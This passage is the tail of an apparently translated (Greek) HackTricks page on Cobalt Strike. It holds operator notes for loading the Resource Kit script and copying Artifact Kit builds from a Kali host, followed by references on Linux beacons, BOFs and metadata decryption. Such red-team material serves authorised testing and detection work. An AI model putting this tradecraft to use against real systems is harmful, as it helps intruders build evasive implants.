cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Cobalt Strike Linux Beacon (προσαρμοσμένο εμφύτευμα PoC)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoader & Linux BOFs](https://github.com/trustedsec/ELFLoader)
- [3] [Πρότυπο nix BOF της Outflank](https://github.com/outflanknl/nix_bof_template)
- [4] [Ανάλυση της Unit42 για την κρυπτογράφηση μεταδεδομένων του Cobalt Strike](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [Ημερολόγιο του SANS ISC για την κίνηση του Cobalt Strike](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: Χαμένοι στη μετάφραση](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: Μέσα από το BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
